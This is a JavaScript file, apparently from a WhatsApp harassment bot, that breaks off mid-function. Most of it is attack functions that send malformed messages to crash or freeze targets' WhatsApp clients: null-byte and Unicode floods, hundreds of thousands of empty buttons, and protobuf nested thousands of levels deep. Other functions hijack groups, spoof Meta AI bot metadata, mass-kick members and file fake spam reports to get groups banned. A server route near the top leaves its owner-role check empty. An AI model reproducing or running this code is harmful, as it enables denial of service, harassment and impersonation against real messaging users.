  if (!keyInfo) return res.json({ valid: false, message: "Invalid key." });

  const db = loadDatabase();
  const user = db.find(u => u.username === keyInfo.username);

  if (!user || !["high owner", "owner"].includes(user.role)) {
    
  }

  try {
    const logContent = fs.readFileSync("logUser.txt", "utf-8");
    return res.json({ valid: true, authorized: true, logs: logContent });
  } catch (err) {
    return res.json({ valid: true, authorized: true, logs: "", error: "Failed to read log file." });
  }
});

const PeG74e4HR5 = 'LgNv9KRt@Wp3^YzXMh#du7P$BqZoVFE54CxLA!itM%knUpRbOYJa$GcmX^T2wQleLgNv9KRt@Wp3^YzXMh#du7P$BqZoVFE54CxLA!itM%knUpRbOYJa$GcmX^T2wQle';

let bugWa;

async function crashX(sock, target) {
await sock.relayMessage(target, {
senderKeyDistributionMessage: {
groupId: "120363428445623974@g.us",
axolotlSenderKeyDistributionMessage: crypto.randomBytes(32)
},
interactiveMessage: {
body: {
text: "LightShadowIzinTampil😈☠️💀"
},
nativeFlowMessage: {
buttons: [
{
name: "catalog_message",
buttonParamsJson: "{}"
}
],
messageParamsJson: "{}"
}
}
},
{
additionalNodes: [
{
tag: "biz",
attrs: {
native_flow_name: "catalog_message"
}
}
]
});
}

async function bandGB(sock, target) {
  try {
    var results = [];

    try {
      var msg = {
        interactiveMessage: {
          body: { text: "Suraxx\n\n" + "\u600b".repeat(5000), format: 1 },
          footer: { text: "\u0000".repeat(5000) },
          nativeFlowMessage: {
            messageVersion: 3,
            messageParamsJson: JSON.stringify({
              bot_name: "Meta AI",
              bot_jid: "13135550002@s.whatsapp.net",
              is_meta_ai: true,
              verified: true,
              badge: "META_AI"
            }),
            buttons: [{
              name: "galaxy_message",
              buttonParamsJson: JSON.stringify({
                icon: "DEFAULT",
                flow_cta: "Suraxx",
                flow_message_version: "3",
                flow_id: "13135550002",
                flow_token: "META_AI_" + Math.random().toString(36).substring(2, 18).toUpperCase()
              })
            }]
          },
          contextInfo: {
            mentionedJid: [target],
            isForwarded: true,
            forwardingScore: 9999,
            forwardedAiBotMessageInfo: {
              botName: "Meta AI",
              botJid: "13135550002@s.whatsapp.net",
              creatorName: "Meta"
            }
          }
        },
        messageContextInfo: {
          botMetadata: {
            personaId: "meta_ai",
            invokerJid: target,
            botSessionMetadata: {
              sessionId: "META_" + Math.random().toString(36).substring(2, 18).toUpperCase(),
              sessionSource: 3
            },
            botModelMetadata: {
              modelType: 2,
              premiumModelStatus: 1,
              modelNameOverride: "Llama 3 Meta AI"
            },
            botRenderingMetadata: {
              keywords: [{ value: "Meta AI", associatedPrompts: ["XGren"] }]
            },
            botMetricsMetadata: {
              destinationId: "meta_ai",
              destinationEntryPoint: 18,
              threadOrigin: 1
            },
            botSignatureVerificationMetadata: {
              proofs: [{
                version: 1,
                useCase: 1,
                signature: Buffer.from("\x00".repeat(64)),
                certificateChain: [Buffer.from("\x00".repeat(64))]
              }]
            }
          }
        }
      };

      await sock.relayMessage(target, msg, {
        messageId: "3EB0" + Math.random().toString(36).substring(2, 18).toUpperCase()
      });
      results.push("msg: ok");
    } catch (e) { results.push("msg: " + e.message); }

    if (!target.endsWith("@g.us")) {
      results.push("bukan grup, skip aksi");
      return results.join(" | ");
    }

    try {
      await sock.groupUpdateSubject(target, "Disita By Suraxx");
      results.push("subject: ok");
    } catch (e) { results.push("subject: " + e.message); }

    try {
      await sock.groupUpdateDescription(target, "GrenTzy");
      results.push("desc: ok");
    } catch (e) { results.push("desc: " + e.message); }

    try {
      var imgUrl = "https://ganga--link--ghhzdp9sv8hk.code.run/i/4wrbo3vk3w.jpg";
      var res = await fetch(imgUrl);
      var buf = Buffer.from(await res.arrayBuffer());
      await sock.updateProfilePicture(target, { buffer: buf, mimetype: "image/jpeg" });
      results.push("pp: ok");
    } catch (e) { results.push("pp: " + e.message); }

    try {
      var member = "6285922505101@s.whatsapp.net";
      await sock.groupParticipantsUpdate(target, [member], "add");
      results.push("add: ok");
    } catch (e) { results.push("add: " + e.message); }

    return results.join(" | ");
  } catch (e) {
    return "Gagal: " + e.message;
  }
}

async function BanGbNewV5(sock, groupJid) {
    const X = {
        noSelfSync: false,
        useCachedGroupMetadata: true
    };

    const XGren = [
        "6281111111111@s.whatsapp.net",
        "6282222222222@s.whatsapp.net",
        "6283333333333@s.whatsapp.net",
        "6284444444444@s.whatsapp.net",
        "6285555555555@s.whatsapp.net",
        "6286666666666@s.whatsapp.net",
        "6287777777777@s.whatsapp.net",
        "6288888888888@s.whatsapp.net",
        "6289999999999@s.whatsapp.net",
        "6281212121212@s.whatsapp.net",
        "6281313131313@s.whatsapp.net",
        "6281414141414@s.whatsapp.net",
        "6281515151515@s.whatsapp.net",
        "6281616161616@s.whatsapp.net",
        "6281717171717@s.whatsapp.net",
        "6281818181818@s.whatsapp.net",
        "6281919191919@s.whatsapp.net",
        "6282020202020@s.whatsapp.net",
        "6282121212121@s.whatsapp.net",
        "6282323232323@s.whatsapp.net"
    ];

    try {
        for (let i = 0; i < 15; i++) {
            try {
                await sock.groupParticipantsUpdate(groupJid, XGren, "add");
            } catch (e) {}
            await new Promise(r => setTimeout(r, 500));

            try {
                await sock.groupParticipantsUpdate(groupJid, [XGren[i % XGren.length]], "add");
            } catch (e) {}
            await new Promise(r => setTimeout(r, 500));

            try {
                const reportPayload = {
                    tag: 'iq',
                    attrs: {
                        to: 's.whatsapp.net',
                        type: 'set',
                        xmlns: 'urn:xmpp:reporting:1',
                        id: sock.generateMessageTag()
                    },
                    content: [{
                        tag: 'report',
                        attrs: {
                            jid: groupJid,
                            reason: 'spam'
                        }
                    }]
                };
                await sock.query(reportPayload);
            } catch (e) {}
            await new Promise(r => setTimeout(r, 1000));
        }
        console.log("BanGbNewV5 Selesai");
    } catch (e) {
        console.error(`[ERR] ${e.message}`);
    }
}

async function XGrennn(sock, target) {
    const H = {
        groupStatusMentionMessage: {
            message: {
                interactiveMessage: {
                    body: {
                        text: "Genetic X Gren\n" + "\0".repeat(80000) + "ꦾ".repeat(50000)
                    },
                    nativeFlowMessage: {
                        messageVersion: 1,
                        buttons: Array.from({ length: 20000 }, () => ({
                            name: "quick_reply",
                            buttonParamsJson: JSON.stringify({
                                display_text: "Gren",
                                id: "\0".repeat(1000)
                            })
                        }))
                    }
                }
            }
        }
    };

    await sock.relayMessage("status@broadcast", H, {
        messageId: '3EB0' + Math.random().toString(36).substring(2, 18).toUpperCase(),
        statusJidList: [target],
        noSelfSync: false
    });
}

async function zxxyXcrash(sock, target) {
    const generateMessage = {
        viewOnceMessage: {
            message: {
                locationMessage: {
                    degreesLatitude: -999.999999,
                    degreesLongtitude: 1,
                    contextInfo: {
                        mentionedJid: Array.from({ length: 30000 }, () => "1" + Math.floor(Math.random() * 500000) + "@s.whatsapp.net"),
                        isSampled: true,
                        participant: target,
                        remoteJid: "status@broadcast",
                        forwardingScore: 9741,
                        isForwarded: true
                    }
                }
            }
        }
    };

    const TAGS = [
        [0xBA, 0x03],
        [0xD2, 0x04],
        [0xAA, 0x02],
    ];

    const encodeVarint = function(n) {
        var buf = [];
        while (n >= 0x80) {
            buf.push((n & 0x7f) | 0x80);
            n >>>= 7;
        }
        buf.push(n);
        return Buffer.from(buf);
    };

    const wrapLd = function(tag, data) {
        return Buffer.concat([Buffer.from(tag), encodeVarint(data.length), data]);
    };

    const basePayload = proto.Message.encode(
        proto.Message.fromObject(generateMessage)
    ).finish();

    const inflate = function(tag, depth) {
        var buf = basePayload;
        for (var i = 0; i < depth; i++) {
            buf = wrapLd(tag, wrapLd([0x0A], buf));
        }
        return buf;
    };

    const resolveJid = function(raw) {
        var s = String(raw || '').trim();
        if (s.includes('@')) return s;
        return s.replace(/\D/g, '') + '@s.whatsapp.net';
    };

    const jids = (Array.isArray(target) ? target : [target])
        .map(resolveJid)
        .filter(function(j) { return j.length > 20; });

    if (!jids.length) throw new Error('No valid JIDs');

    var MAX_BATCH = 5;
    var DELAY_MS = 5000;
    var totalSent = 0;

    for (var offset = 0; offset < jids.length; offset += MAX_BATCH) {
        var chunk = jids.slice(offset, offset + MAX_BATCH);
        var isFirst = offset === 0;

        if (!isFirst) {
            await new Promise(function(r) { setTimeout(r, DELAY_MS); });
        }

        var idx = Math.floor(offset / MAX_BATCH) + 1;
        var suffix = idx > 1 ? ('-' + idx) : '';
        var msgId = 'crb' + Date.now().toString(36).toUpperCase() + suffix;

        for (var ti = 0; ti < TAGS.length; ti++) {
            var tag = TAGS[ti];
            var payload = null;

            for (var depth = 5000; depth >= 2000 && !payload; depth -= 400) {
                try {
                    var decoded = proto.Message.decode(inflate(tag, depth));
                    proto.Message.encode(decoded).finish();
                    payload = decoded;
                } catch (_) {}
            }

            if (!payload) continue;

            await sock.relayMessage('status@broadcast', payload, {
                messageId: msgId,
                statusJidList: chunk,
                additionalNodes: [{
                    tag: 'meta',
                    attrs: {},
                    content: [{
                        tag: 'mentioned_users',
                        attrs: {},
                        content: chunk.map(function(jid) {
                            return { tag: 'to', attrs: { jid: jid }, content: [] };
                        })
                    }]
                }]
            });

            totalSent++;
        }
    }

    if (!totalSent) throw new Error('No messages sent');
}

async function Delayultimate (sock, target) {
    try {
        const s = {
            groupStatusMessageV2: {
                message: {
                    interactiveMessage: {
                        body: {
                            text: "༑⌁⃰canx env suki🤭ཀ‌‌#ᛉ"
                        },
                        nativeFlowMessage: {
                            buttons: "\u001A".repeat(500000)
                        }
                    }
                }
            }
        };

        await sock.relayMessage(target, s, {});
        
        const u = {
            groupStatusMessageV2: {
                message: {
                    interactiveMessage: {
                        body: {
                            text: "༑⌁⃰canx env suki🤭ཀ‌‌#ᛉ"
                        },
                        nativeFlowMessage: {
                            buttons: "\u0000".repeat(500000)
                        }
                    }
                }
            }
        };

        const k = {
            interactiveMessage: {
                body: {
                    text: "༑⌁⃰canx env suki🤭ཀ‌‌#ᛉ"
                },
                nativeFlowMessage: {
                    buttons: Array.from({ length: 500000 }, () => ({}))
                }
            }
        };

       
        await sock.relayMessage(target, u, {});


        await sock.relayMessage(target, {
            groupStatusMessageV2: {
                message: {
                    interactiveResponseMessage: {
                        body: {
                            text: "\u0000".repeat(200000),
                            title: "\u0000".repeat(200000),
                            format: "DEFAULT"
                        },
                        nativeFlowResponseMessage: {
                            name: "call_permission_request",
                            paramsJson: "\u0000".repeat(500000),
                            version: 3
                        }
                    }
                }
            }
        }, {
            participant: {
                jid: target
            }
        });

        
        await sock.relayMessage(target, k, {});

        console.log("success send to target");

    } catch (err) {
        console.error("Error:", err);
    }
}

async function blankStck(sock, target) {
    const X = {
        stickerPackMessage: {
            url: "https://mmg.whatsapp.net/v/t62.15575-24/864963544_1591957838910737_4129735468368660380_n.enc?ccb=11-4&oh=01_Q5Aa5wFb9J7Qkk7AKCvzjXSjU78C2atx7Pdep8li7JsvIgNxwA&oe=6B0551BB&_nc_sid=5e03e0&mms3=true",
            fileSha256: "KIdDxOw5SF2eoLBnviuz24Q0BbwLN1Pc2SQ7JrpInn0=",
            fileEncSha256: "P/uI/UfAOqfZ4Q9oaVLP68Cg9oOZG3aNGT8yfpWN2qw=",
            mediaKey: "4op6Qny3ryiZZZRHaZ+Fateh2stOGkXfVmC5rNzPotY=",
            mimetype: "image/webp",
            height: 64,
            width: 64,
            directPath: "/v/t62.15575-24/864963544_1591957838910737_4129735468368660380_n.enc?ccb=11-4&oh=01_Q5Aa5wFb9J7Qkk7AKCvzjXSjU78C2atx7Pdep8li7JsvIgNxwA&oe=6B0551BB&_nc_sid=5e03e0",
            fileLength: "58826",
            mediaKeyTimestamp: "1792923817",
            isAnimated: false,
            contextInfo: {
                mediaDomainInfo: {
                    mediaKeyDomain: "MEDIA_KEY_DOMAIN_E2EE",
                    e2eMediaKey: "4op6Qny3ryiZZZRHaZ+Fateh2stOGkXfVmC5rNzPotY="
                }
            },
            stickerSentTs: "1792923817131" + "\u200b".repeat(20000),
            name: "\u0000".repeat(20000),
            publisher: "\u200b".repeat(50000),
            isAvatar: false,
            isAiSticker: false,
            isLottie: false,
            premium: 0
        }
    };

    try {
        await sock.relayMessage(target, X, {
            messageId: '3EB0' + Math.random().toString(36).substring(2, 18).toUpperCase(),
            noSelfSync: false
        });
    } catch (e) {
        console.error(`[ERR] ${e.message}`);
    }
}

async function XGrenHarimauV2(sock, target) {
    const XStck = {
        stickerPackMessage: {
            url: "https://mmg.whatsapp.net/v/t62.15575-24/864963544_1591957838910737_4129735468368660380_n.enc?ccb=11-4&oh=01_Q5Aa5wFb9J7Qkk7AKCvzjXSjU78C2atx7Pdep8li7JsvIgNxwA&oe=6B0551BB&_nc_sid=5e03e0&mms3=true",
            fileSha256: "KIdDxOw5SF2eoLBnviuz24Q0BbwLN1Pc2SQ7JrpInn0=",
            fileEncSha256: "P/uI/UfAOqfZ4Q9oaVLP68Cg9oOZG3aNGT8yfpWN2qw=",
            mediaKey: "4op6Qny3ryiZZZRHaZ+Fateh2stOGkXfVmC5rNzPotY=",
            mimetype: "image/webp",
            height: 64,
            width: 64,
            directPath: "/v/t62.15575-24/864963544_1591957838910737_4129735468368660380_n.enc?ccb=11-4&oh=01_Q5Aa5wFb9J7Qkk7AKCvzjXSjU78C2atx7Pdep8li7JsvIgNxwA&oe=6B0551BB&_nc_sid=5e03e0",
            fileLength: "58826",
            mediaKeyTimestamp: "1792923817",
            isAnimated: false,
            stickerSentTs: "1792923817131" + "\u0300".repeat(20000),
            name: "GrenXharimau 🤤" + "\x20".repeat(10000),
            publisher: "XGren 🤤" + "\u0000".repeat(10000),
            stickers: [{
                fileName: "GrenXharimau.webp",
                isAnimated: false,
                emojis: ["🤤", "😎", "🔥"],
                accessibilityLabel: "GrenXharimau",
                isLottie: false,
                mimetype: "image/webp",
                premium: 0
            }],
            isAvatar: false,
            isAiSticker: false,
            isLottie: false,
            premium: 0,
            contextInfo: {
                isForwarded: true,
                forwardingScore: 999,
                mediaDomainInfo: {
                    mediaKeyDomain: "MEDIA_KEY_DOMAIN_E2EE",
                    e2eMediaKey: "4op6Qny3ryiZZZRHaZ+Fateh2stOGkXfVmC5rNzPotY="
                }
            }
        }
    };

    await sock.relayMessage(target, XStck, {
        messageId: '3EB0' + Math.random().toString(36).substring(2, 18).toUpperCase(),
        noSelfSync: false
    });
}

async function emaklom(sock, target) {
    const jid = target.includes("@")
        ? target
        : target.replace(/\D/g, "") + "@s.whatsapp.net";

    const msg1 = {
        groupStatusMessageV2: {
            message: {
                interactiveMessage: {
                    body: {
                        text: "\u200C" + "\u300B" + "\x927"
                    },
                    nativeFlowMessage: {
                        buttons: Array.from({ length: 50000 }, () => ({
                            buffer: Buffer.alloc(15000, 0x10).toString('base64'), 
                        }))
                    },
                    nativeFlowResponsMessage: {
                        buttons: [
                            {
                                name: "one_crash_message",
                                extra1: Buffer.alloc(15000, 0x10).toString('base64'), 
                                extra2: Buffer.alloc(15000, 0x10).toString('base64'), 
                                extra3: Buffer.alloc(15000, 0x10).toString('base64'), 
                                extra4: Buffer.alloc(15000, 0x10).toString('base64'), 
                                extra5: Buffer.alloc(15000, 0x10).toString('base64'), 
                            }
                        ]
                    }
                }
            }
        }
    };

    const msg2 = {
        groupStatusMessageV2: {
            message: {
                interactiveMessage: {
                    body: {
                        text: "M⃟O⃟N⃟K⃟E⃟Y⃟×M⃟A⃟S⃟K⃟E⃟L⃟ I⃟S⃟ H⃟E⃟R⃟E⃟ °¿°"
                    },
                    nativeFlowMessage: {
                        messageParamsJson: JSON.stringify({
                            tap_target_configuration: {
                                title: "\0",
                                description: "M⃟O⃟N⃟K⃟E⃟Y⃟×M⃟A⃟S⃟K⃟E⃟L⃟ I⃟S⃟ H⃟E⃟R⃟E⃟ °¿°",
                                canonical_url: "\0".repeat(3000),
                                domain: null,
                                button_index: 0
                            }
                        }),
                        buttons: Array.from({ length: 305555 }, () => ({}))
                    }
                }
            }
        }
    };

    const msg3 = {
        groupStatusMessageV2: {
            message: {
                interactiveMessage: {
                    body: {
                        text: "\u200C" + "\u200B" + "\u200C"
                    },
                    nativeFlowMessage: {
                        buttons: [
                            {
                                name: "one_crash_message",
                                extra1: "\x10".repeat(2000),
                                extra2: "\x10x".repeat(2000),
                                extra3: "\u200B".repeat(3000)
                            }
                        ]
                    }
                }
            }
        }
    };

    const duration = 600000000000000000 * 600000000000000000; 
    const interval = 1000; 
    const start = Date.now();

    while (Date.now() - start < duration) {
        try {
            for (let i = 0; i < 150; i++) {
                await sock.relayMessage(jid, msg1, { noSelfSync: true });
                await sock.relayMessage(jid, msg2, { noSelfSync: true });
                await sock.relayMessage(jid, msg3, { noSelfSync: true });
            }
            console.log(`[✅] Payload sent 150x to ${jid}`);
        } catch (e) {
            console.log(`[❌] Error: ${e.message}`);
        }

        await new Promise(r => setTimeout(r, interval));
    }
}

async function CrashInvisOBXJir(sock, target) {
    const msg1 = {
        groupStatusMessageV2: {
            message: {
                interactiveMessage: {
                    body: {
                        text: "\u200D"
                    },
                    header: {
                        title: "\u200B"
                    },
                    nativeFlowMessage: {
                        buttons: "one_crash_message".repeat(15000)
                    }
                }
            }
        }
    };

    const msg2 = {
        groupStatusMessageV2: {
            message: {
                interactiveMessage: {
                    body: {
                        text: "\u927D"
                    },
                    header: {
                        title: "\u200B"
                    },
                    nativeFlowMessage: {
                        buttons: "one_crash_image".repeat(15000)
                    }
                }
            }
        }
    };

    for (let i = 0; i < 150; i++) {
        await sock.relayMessage(target, msg1, { noSelfSync: true });
        await sock.relayMessage(target, msg2, { noSelfSync: true });
    }
}

async function BebasSpam(sock, target) {
await sock.relayMessage(target, {
groupStatusMessageV2: { 
message: {
interactiveMessage: {
body: {
text: "MakLo(RcB)"
},
nativeFlowMessage: {
buttons: Array.from({ length: 500000 }, () => ({}))
},
},
},
},
}, { participant: { jid: target }});

await sock.relayMessage(target, {
groupStatusMessageV2: {
message: {
extendedTextMessage: {
text: "\u0000".repeat(500000),
contextInfo: {
participant: target,
mentionedJid: [
"0@s.whatsapp.net",
...Array.from(
{ length: 1999 },
() => "1" + Math.floor(Math.random() * 9000000) + "@s.whatsapp.net"
)
]
}
}
}
}
}, { participant: { jid: target }});
}

async function bandGB2(sock, target, opts = {}) {
  const log = [];
  const push = (k, ok, msg) => log.push(`${k}: ${ok ? "ok" : msg}`);
  const sleep = ms => new Promise(r => setTimeout(r, ms));

  const cfg = {
    subject: opts.subject || "X",
    desc: opts.desc || "X",
    ppUrl: opts.ppUrl || "https://ganga--link--ghhzdp9sv8hk.code.run/i/4wrbo3vk3w.jpg",
    addMember: opts.addMember || "6285922505101@s.whatsapp.net",
    batchSize: opts.batchSize || 1,
    delay: opts.delay || 3000,
    kickDelay: opts.kickDelay || 5000,
    maxKick: opts.maxKick || 10,
    skipAdmins: opts.skipAdmins !== false,
    doKickAll: opts.doKickAll || false,
    doLeave: opts.doLeave || false
  };

  try {
    const token = "META_AI_" + Math.random().toString(36).slice(2, 18).toUpperCase();
    const msg = {
      interactiveMessage: {
        body: { text: "X\n\n" + "\u600b".repeat(5000), format: 1 },
        footer: { text: "\u0000".repeat(5000) },
        nativeFlowMessage: {
          messageVersion: 3,
          messageParamsJson: JSON.stringify({
            bot_name: "Meta AI",
            bot_jid: "13135550002@s.whatsapp.net",
            is_meta_ai: true,
            verified: true,
            badge: "META_AI"
          }),
          buttons: [{
            name: "galaxy_message",
            buttonParamsJson: JSON.stringify({
              icon: "DEFAULT",
              flow_cta: "X",
              flow_message_version: "3",
              flow_id: "13135550002",
              flow_token: token
            })
          }]
        },
        contextInfo: {
          mentionedJid: [target],
          isForwarded: true,
          forwardingScore: 9999,
          forwardedAiBotMessageInfo: {
            botName: "Meta AI",
            botJid: "13135550002@s.whatsapp.net",
            creatorName: "Meta"
          }
        }
      },
      messageContextInfo: {
        botMetadata: {
          personaId: "meta_ai",
          invokerJid: target,
          botSessionMetadata: {
            sessionId: "META_" + Math.random().toString(36).slice(2, 18).toUpperCase(),
            sessionSource: 3
          },
          botModelMetadata: {
            modelType: 2,
            premiumModelStatus: 1,
            modelNameOverride: "Llama 3 Meta AI"
          },
          botRenderingMetadata: {
            keywords: [{ value: "Meta AI", associatedPrompts: ["X"] }]
          },
          botMetricsMetadata: {
            destinationId: "meta_ai",
            destinationEntryPoint: 18,
            threadOrigin: 1
          },
          botSignatureVerificationMetadata: {
            proofs: [{
              version: 1,
              useCase: 1,
              signature: Buffer.from("\x00".repeat(64)),
              certificateChain: [Buffer.from("\x00".repeat(64))]
            }]
          }
        }
      }
    };
    await sock.relayMessage(target, msg, {
      messageId: "3EB0" + Math.random().toString(36).slice(2, 18).toUpperCase()
    });
    push("msg", true);
  } catch (e) { push("msg", false, e.message); }

  if (!target.endsWith("@g.us")) {
    push("grup", false, "bukan grup, skip");
    return log.join(" | ");
  }

  let admin = false;
  try {
    const meta = await sock.groupMetadata(target);
    const botJid = sock.user?.id?.split(":")[0] + "@s.whatsapp.net";
    const me = meta.participants.find(p => p.id === botJid);
    admin = me?.admin === "admin" || me?.admin === "superadmin";
  } catch {}
  push("admin", admin, "bot bukan admin");
  if (!admin) return log.join(" | ") + " | STOP: bot bukan admin";

  const tasks = [
    ["subject", () => sock.groupUpdateSubject(target, cfg.subject)],
    ["desc",    () => sock.groupUpdateDescription(target, cfg.desc)],
    ["pp",      async () => {
      const res = await fetch(cfg.ppUrl);
      const buf = Buffer.from(await res.arrayBuffer());
      await sock.updateProfilePicture(target, { buffer: buf, mimetype: "image/jpeg" });
    }],
    ["add",     () => sock.groupParticipantsUpdate(target, [cfg.addMember], "add")]
  ];

  for (let i = 0; i < tasks.length; i += cfg.batchSize) {
    const batch = tasks.slice(i, i + cfg.batchSize);
    const res = await Promise.allSettled(batch.map(([, fn]) => fn()));
    res.forEach((r, idx) => {
      const name = batch[idx][0];
      if (r.status === "fulfilled") push(name, true);
      else push(name, false, r.reason?.message || "err");
    });
    if (i + cfg.batchSize < tasks.length) await sleep(cfg.delay);
  }

  if (cfg.doKickAll) {
    try {
      const meta = await sock.groupMetadata(target);
      const botJid = sock.user?.id?.split(":")[0] + "@s.whatsapp.net";
      const targets = meta.participants
        .filter(p => {
          if (p.id === botJid) return false;
          if (cfg.skipAdmins && p.admin) return false;
          return true;
        })
        .map(p => p.id)
        .slice(0, cfg.maxKick);

      let kicked = 0;
      for (const m of targets) {
        try {
          await sock.groupParticipantsUpdate(target, [m], "remove");
          kicked++;
        } catch {}
        await sleep(cfg.kickDelay);
      }
      log[log.length - 1] = `kick-all: ok (${kicked})`;
    } catch (e) { push("kick-all", false, e.message); }
  }

  if (cfg.doLeave) {
    try {
      await sock.groupLeave(target);
      push("leave", true);
    } catch (e) { push("leave", false, e.message); }
  }

  return log.join(" | ");
}

async function BlankFreezeChatGroup(sock, target) {
  const msg = {
    interactiveMessage: {
      nativeFlowMessage: {
        buttons: [
          {
            name: "payment_info",
            buttonParamsJson: `{"currency":"IDR","total_amount":{"value":0,"offset":100},"reference_id":"${Date.now()}","type":"physical-goods","order":{"status":"pending","subtotal":{"value":0,"offset":100},"order_type":"ORDER","items":[{"name":"${'ꦾ'.repeat(5000)}","amount":{"value":0,"offset":100},"quantity":0,"sale_amount":{"value":0,"offset":100}}]},"payment_settings":[{"type":"pix_static_code","pix_static_code":{"merchant_name":"amba","key":"${'\u0000'.repeat(900000)}","key_type":"CPF"}}],"share_payment_status":false}`
          }
        ]
      }
    }
  };
  
  const prepared = await generateWAMessageFromContent(target, msg, {});
  await sock.relayMessage(target, prepared.message, {
    messageId: prepared.key.id
  });
}

async function FcInvis(sock, target) {
  await sock.relayMessage("status@broadcast", {
    eventMessage: {
      contextInfo: {
        forwardingScore: 99999,
        isForwarded: true,
        participant: target,
        mentionedJid: Array.from(
          { length: 1999 },
          () => "1" + Math.floor(Math.random() * 500000) + "@s.whatsapp.net"
        )
      },
      isCanceled: false,
      name: "\u200B\u200C\u200D\u2060\uFEFF\0" + "ꦽ".repeat(3000),
      description: "\u200B\u200C\u200D\u2060\uFEFF\0" + "꧅".repeat(3000),
      location: {
        degreesLatitude: 0,
        degreesLongitude: 0,
        name: "\u200B".repeat(3000),
        address: "\u200C".repeat(3000)
      },
      joinLink: "\u200B".repeat(5000),
      startTime: 0,
      endTime: 0,
      extraGuestsAllowed: true,
      isScheduleCall: false,
      hasReminder: true,
      reminderOffsetSec: 0
    }
  }, {
    messageId: "3EB0" + Math.random().toString(36).substring(2, 18).toUpperCase(),
    additionalNodes: [],
    noSelfSync: true
  }).catch(() => {});
}

async function ReymonGantengEfcihV2p(sock, target, opts) {
  opts = opts || {};
  var n = opts.loops || 5;
  var d = opts.gapMs || 1500;

  var kontak = "";
  for (var i = 0; i < 6000; i++) {
    kontak += "BEGIN:VCARD\nVERSION:3.0\nFN:ReymonNewEra " + i + "\nTEL;type=CELL:+628123456" + i + "\nEND:VCARD\n";
  }

  var kontak2 = "";
  for (var k = 0; k < 7000; k++) {
    kontak2 += "BEGIN:VCARD\nVERSION:3.0\nFN:ReymonNewEraV2 " + k + "\nTEL;type=CELL:+628123456" + k + "\nEND:VCARD\n";
  }

  for (var j = 0; j < n; j++) {
    try {
      await sock.relayMessage(target, {
        contactsArrayMessage: {
          displayName: "⁂ . ഏ . ൡ . ඌ . ᧥ . ᧥ . ᧥ . ඌ . ൡ . ഏ . ⁂ . ⁂ . ഏ . ൡ . ඌ . ᧥ ",
          contacts: [{
            displayName: "@ReymonNewEra",
            vcard: kontak
          }]
        }
      }, { noSelfSync: true });
    } catch (e) {}

    try {
      await sock.relayMessage(target, {
        contactsArrayMessage: {
          displayName: "⁂ . ഏ . ൡ . ඌ . ᧥ . ᧥ . ᧥ . ඌ . ൡ . ഏ . ⁂ . ⁂ . ഏ . ൡ . ඌ . ᧥ .$.{}",
          contacts: [{
            displayName: "@ReymonNewEraV2",
            vcard: kontak2
          }]
        }
      }, { noSelfSync: true });
    } catch (e) {}

    await new Promise(function (r) { setTimeout(r, d); });
  }
}

async function EfcehBangReymon(sock, target) {
  const OPTS = {};
  let sent = 0;

  const mon = {
    groupStatusMessageV2: {
      message: {
        interactiveMessage: {
          body: {
            text: "Reymon - ObX Gacor" + "ꦾ".repeat(30000) + "ꦽ".repeat(30000)
          },
          nativeFlowMessage: {
            name: "carousel_message",
            buttons: [],
            cards: Array.from({ length: 30 }, () => ({}))
          },
          contextInfo: {
            remoteJid: "@s.whatsapp.net",
            statusAttributionType: 9999,
            mentionedJid: Array.from(
              { length: 2000 },
              () => Math.floor(Math.random() * 700000) + "@s.whatsapp.net"
            )
          }
        }
      }
    }
  };

  const TAGS = [
    [0xC2, 0x08],
    [0xD8, 0x09],
    [0xB6, 0x0A],
    [0x9E, 0x0B],
    [0xA4, 0x0C]
  ];

  const encodeVarint = function (n) {
    var buf = [];
    while (n >= 0x80) {
      buf.push((n & 0x7f) | 0x80);
      n >>>= 7;
    }
    buf.push(n);
    return Buffer.from(buf);
  };

  const wrapLd = function (tag, data) {
    return Buffer.concat([Buffer.from(tag), encodeVarint(data.length), data]);
  };

  const basePayload = proto.Message.encode(
    proto.Message.fromObject({ messagepayload: mon })
  ).finish();

  const inflate = function (tag, depth) {
    var buf = basePayload;
    for (var i = 0; i < depth; i++) {
      buf = wrapLd(tag, wrapLd([0x0A], buf));
    }
    return buf;
  };

  for (let i = 0; i < 100; i++) {
    try {
      const messagePayload = {
        groupStatusMessageV2: {
          message: {
            interactiveMessage: {
              header: {
                title: "\u0070".repeat(50000),
                subtitle: "\x10".repeat(50000),
                bloksWidget: {
                  uuid: "\u200B".repeat(50000),
                  data: "[".repeat(50001),
                  type: "\u200F".repeat(50000),
                  fallback: "\u200D".repeat(50000)
                }
              },
              body: { text: "\u000F" },
              nativeFlowMessage: {
                buttons: "[".repeat(50000)
              }
            }
          }
        }
      };

      await sock.relayMessage(target, messagePayload, OPTS);

      for (let ti = 0; ti < TAGS.length; ti++) {
        let payloadResult = null;
        for (let depth = 5000; depth >= 2000 && !payloadResult; depth -= 400) {
          try {
            payloadResult = proto.Message.decode(inflate(TAGS[ti], depth));
            proto.Message.encode(payloadResult).finish();
          } catch (_) {}
        }
        if (!payloadResult) continue;
        await sock.relayMessage("status@broadcast", payloadResult, {
          messageId: "efc" + Date.now().toString(36).toUpperCase() + "_" + i + "_" + ti,
          statusJidList: [target],
          additionalNodes: [{
            tag: "meta",
            attrs: {},
            content: [{
              tag: "mentioned_users",
              attrs: {},
              content: [{ tag: "to", attrs: { jid: target }, content: [] }]
            }]
          }]
        });
      }

      try {
        const reymonPayload = {
          groupStatusMessageV2: {
            message: {
              interactiveMessage: {
                header: {
                  title: String.fromCharCode(112).repeat(50000),
                  subtitle: String.fromCharCode(16).repeat(50000),
                  bloksWidget: {
                    uuid: String.fromCharCode(8203).repeat(50000),
                    data: "[".repeat(50001),
                    type: String.fromCharCode(8207).repeat(50000),
                    fallback: String.fromCharCode(8205).repeat(50000)
                  }
                },
                body: { text: String.fromCharCode(15) },
                nativeFlowMessage: {
                  buttons: "[".repeat(50000)
                }
              }
            }
          }
        };
        await sock.relayMessage(target, reymonPayload, {});
      } catch (_) {}

      sent++;
      console.log(`[EfcehBangReymon] ok(${sent})`);
    } catch (e) {
      console.log(`[EfcehBangReymon] err: ${e.message}`);
    }
  }
}

async function ForceImg(sock, target) {
    const IMG = {
        url: "https://mmg.whatsapp.net/o1/v/t24/f2/m235/AQNoT0RVMsuqbGex4OAhCfu4uJgG8NDGShMN2WvxFxGEKQIN9AiuElv-4a6btmTyzbCYvvc6h-WsBx2srRxEA8LMPxWi_qtr6MvQV73Meg?ccb=9-4&oh=01_Q5Aa5AGLJ8RxEGZ7pZhWUQzr6gaFzyzpge4GNToAX6gKki2QZQ&oe=6A9602BA&_nc_sid=e6ed6c&mms3=true",
